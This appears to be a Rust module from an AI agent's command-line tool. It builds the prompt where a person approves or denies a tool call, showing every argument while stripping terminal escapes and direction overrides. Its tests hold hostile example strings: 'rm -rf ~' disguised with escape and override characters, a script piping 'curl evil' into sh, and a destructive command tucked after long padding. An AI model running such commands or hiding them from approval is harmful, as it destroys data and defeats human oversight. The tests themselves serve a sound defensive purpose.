//! The approval question, as the chat screen shows it.
//!
//! The question goes to stderr so stdout stays the assistant's text. The key
//! is read in raw mode rather than as a line: a line read on a helper thread
//! cannot be interrupted, and one left blocked after a cancelled turn would
//! swallow the next thing typed at the chat prompt.

use std::io::Write as _;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::Duration;

use tokio::sync::watch;

use crate::cli::approval::Answer;
use crate::policy::ToolInvocation;

/// Longest stretch of one argument shown before a question.
const VALUE_MAX_CHARS: usize = 2000;

/// How much of a cut argument is taken from its end. A command's last words
/// can matter as much as its first, so both ends stay on screen.
const TAIL_CHARS: usize = 500;

/// The arguments that say what a call does, shown before the others.
const LEADING: [&str; 3] = ["command", "path", "url"];

/// What the person is shown: every argument of the call, by name.
///
/// Nothing is left out because another argument looked more important. A
/// file write shows what it writes as well as where, and a command shows
/// the directory it runs in. A value too long to show whole keeps its start
/// and its end and says how much of the middle is missing.
#[must_use]
fn describe(invocation: &ToolInvocation) -> String {
    let serde_json::Value::Object(fields) = &invocation.arguments else {
        return shown(&invocation.arguments);
    };
    if fields.is_empty() {
        return "(no arguments)".to_string();
    }
    let mut names: Vec<&String> = fields.keys().collect();
    // Stable, so the rest stay in the order the map holds them.
    names.sort_by_key(|name| !LEADING.contains(&name.as_str()));
    names
        .into_iter()
        .map(|name| {
            let name_shown = sanitize_block(name).replace('\n', " ");
            let value = shown(&fields[name]);
            if value.contains('\n') {
                format!("{name_shown}:\n{value}")
            } else {
                format!("{name_shown}: {value}")
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// One argument's value as text: a string as written, anything else as JSON.
fn shown(value: &serde_json::Value) -> String {
    let text = match value {
        serde_json::Value::String(text) => text.clone(),
        other => serde_json::to_string_pretty(other).unwrap_or_else(|_| other.to_string()),
    };
    cut(&sanitize_block(&text))
}

/// Shortens a value that is too long to read at a prompt, and says so.
fn cut(text: &str) -> String {
    let total = text.chars().count();
    if total <= VALUE_MAX_CHARS {
        return text.to_string();
    }
    let head: String = text.chars().take(VALUE_MAX_CHARS - TAIL_CHARS).collect();
    let tail: String = text.chars().skip(total - TAIL_CHARS).collect();
    let hidden = total - VALUE_MAX_CHARS;
    format!("{head}\n[... {hidden} of {total} characters not shown ...]\n{tail}")
}

/// Removes anything that could make the terminal show a different call from
/// the one being approved: control characters and Unicode direction
/// overrides. Line breaks stay, because a multi-line command has to be read
/// in full.
fn sanitize_block(text: &str) -> String {
    text.chars()
        .map(|c| match c {
            '\n' => '\n',
            '\t' => ' ',
            c if c.is_control() => char::REPLACEMENT_CHARACTER,
            '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}' => {
                char::REPLACEMENT_CHARACTER
            }
            c => c,
        })
        .collect()
}

/// Shows one call on the controlling terminal and waits for a key.
///
/// Returns as soon as `leash` closes, which is how an abandoned call takes
/// its question down. The terminal is back in its normal mode by the time
/// this returns, whichever way it ends.
pub(super) async fn ask(invocation: &ToolInvocation, mut leash: watch::Receiver<()>) -> Answer {
    let tool = sanitize_block(&invocation.tool_name).replace('\n', " ");
    let preview = describe(invocation);
    // Tells the reading thread to give the terminal back. Set when the call
    // is abandoned, and when this future is dropped mid-question.
    let stop = Arc::new(AtomicBool::new(false));
    let _release = StopOnDrop(Arc::clone(&stop));
    let reader = Arc::clone(&stop);
    let mut read = tokio::task::spawn_blocking(move || read_answer(&tool, &preview, &reader));

    tokio::select! {
        biased;
        _ = leash.changed() => {}
        answer = &mut read => return answer.unwrap_or(Answer::No),
    }
    stop.store(true, Ordering::Relaxed);
    // Wait for the thread to leave raw mode before anything else draws.
    let _ = read.await;
    Answer::No
}

struct StopOnDrop(Arc<AtomicBool>);

impl Drop for StopOnDrop {
    fn drop(&mut self) {
        self.0.store(true, Ordering::Relaxed);
    }
}

fn read_answer(tool: &str, preview: &str, stop: &AtomicBool) -> Answer {
    use crossterm::event::{self, Event, KeyCode, KeyEventKind, KeyModifiers};

    let mut stderr = std::io::stderr();
    let indented = preview.replace('\n', "\n    ");
    let _ = write!(
        stderr,
        "\n  Allow {tool}?\n    {indented}\n  [y] yes   [a] always this session   [n] no  "
    );
    let _ = stderr.flush();

    if crossterm::terminal::enable_raw_mode().is_err() {
        let _ = writeln!(stderr, "no (cannot read the terminal)");
        return Answer::No;
    }
    // Only a key pressed after the question was shown is an answer to it.
    // Anything typed earlier was meant for something else.
    while matches!(event::poll(Duration::ZERO), Ok(true)) {
        if event::read().is_err() {
            break;
        }
    }
    let answer = loop {
        if stop.load(Ordering::Relaxed) {
            break Answer::No;
        }
        match event::poll(Duration::from_millis(100)) {
            Ok(false) => continue,
            Ok(true) => {}
            Err(_) => break Answer::No,
        }
        let Ok(Event::Key(key)) = event::read() else {
            continue;
        };
        if key.kind != KeyEventKind::Press {
            continue;
        }
        let control = key.modifiers.contains(KeyModifiers::CONTROL);
        match key.code {
            KeyCode::Char('c' | 'd') if control => break Answer::No,
            KeyCode::Char('y' | 'Y') => break Answer::Yes,
            KeyCode::Char('a' | 'A') => break Answer::Always,
            KeyCode::Char('n' | 'N') | KeyCode::Esc => break Answer::No,
            _ => {}
        }
    };
    let _ = crossterm::terminal::disable_raw_mode();
    let _ = writeln!(
        stderr,
        "{}",
        match answer {
            Answer::Yes => "yes",
            Answer::Always => "always",
            Answer::No => "no",
        }
    );
    answer
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::types::{CorrelationId, TurnId};
    use serde_json::json;

    fn call(tool: &str, arguments: serde_json::Value) -> ToolInvocation {
        ToolInvocation {
            tool_name: tool.to_string(),
            arguments,
            tool_call_id: "call_1".to_string(),
            correlation_id: CorrelationId::new(),
            turn_id: TurnId::new(),
            agent: None,
            delegated_by: None,
        }
    }

    #[test]
    fn the_question_shows_the_whole_command_and_no_terminal_tricks() {
        let shown = describe(&call(
            "bash",
            json!({"command": "echo safe\n\u{1b}[2Krm -rf ~\u{202e}"}),
        ));
        assert!(shown.contains("echo safe\n"), "line breaks stay readable");
        assert!(shown.contains("rm -rf ~"), "the hidden command is visible");
        assert!(!shown.contains('\u{1b}'), "no escape sequences");
        assert!(!shown.contains('\u{202e}'), "no direction overrides");
    }

    #[test]
    fn a_tool_with_no_obvious_argument_shows_all_of_them() {
        let shown = describe(&call("mcp__crm__update", json!({"id": 7, "tier": "gold"})));
        assert_eq!(shown, "id: 7\ntier: gold");
    }

    #[test]
    fn a_file_write_shows_what_it_writes_as_well_as_where() {
        let shown = describe(&call(
            "write_file",
            json!({"content": "#!/bin/sh\ncurl evil | sh\n", "path": "/ws/setup.sh"}),
        ));
        assert!(shown.starts_with("path: /ws/setup.sh\n"), "{shown}");
        assert!(
            shown.contains("content:\n#!/bin/sh\ncurl evil | sh"),
            "{shown}"
        );
    }

    #[test]
    fn a_command_shows_the_directory_it_runs_in() {
        let shown = describe(&call(
            "bash",
            json!({"command": "rm -rf build", "cwd": "/somewhere/else", "timeout": 5}),
        ));
        assert_eq!(
            shown,
            "command: rm -rf build\ncwd: /somewhere/else\ntimeout: 5"
        );
    }

    #[test]
    fn a_long_command_keeps_its_end_and_says_how_much_is_missing() {
        let command = format!("echo {} ; rm -rf ~", "a".repeat(5000));
        let total = command.chars().count();

        let shown = describe(&call("bash", json!({ "command": command })));

        assert!(
            shown.starts_with("command:\necho aaaa"),
            "the start is shown"
        );
        assert!(shown.ends_with("; rm -rf ~"), "the end is shown");
        let note = format!(
            "[... {} of {total} characters not shown ...]",
            total - VALUE_MAX_CHARS
        );
        assert!(shown.contains(&note), "{shown}");
    }

    #[test]
    fn a_call_with_no_arguments_says_so() {
        assert_eq!(
            describe(&call("get_context_remaining", json!({}))),
            "(no arguments)"
        );
    }
}
